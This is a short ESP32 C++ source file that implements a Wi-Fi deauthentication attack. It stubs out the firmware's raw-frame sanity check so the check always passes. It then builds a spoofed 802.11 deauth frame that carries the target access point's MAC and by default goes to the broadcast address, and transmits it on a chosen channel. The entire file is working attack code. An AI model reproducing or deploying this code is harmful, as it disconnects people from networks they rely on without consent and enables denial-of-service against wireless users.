#include "esp_wifi_types_generic.h"
#include "esp_wifi.h"
#include <cstring>
#include <stdint.h>
#include "wifi-deauth.h"

uint8_t target_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0; // 0 = Success
}

void deauth(const uint8_t* mac, int channel){

  uint8_t deauth_frame[26] = {
      0xC0, 0x00,
      0x00, 0x00,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
      0x11, 0x22, 0x33, 0x44, 0x55, 0x66,
      0x11, 0x22, 0x33, 0x44, 0x55, 0x66,
      0x00, 0x00,
      0x07, 0x00
  };

  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  memcpy(&deauth_frame[4], target_mac, 6);
  memcpy(&deauth_frame[10], mac, 6);
  memcpy(&deauth_frame[16], mac, 6);

  esp_wifi_80211_tx(WIFI_IF_STA, deauth_frame, sizeof(deauth_frame), false);
}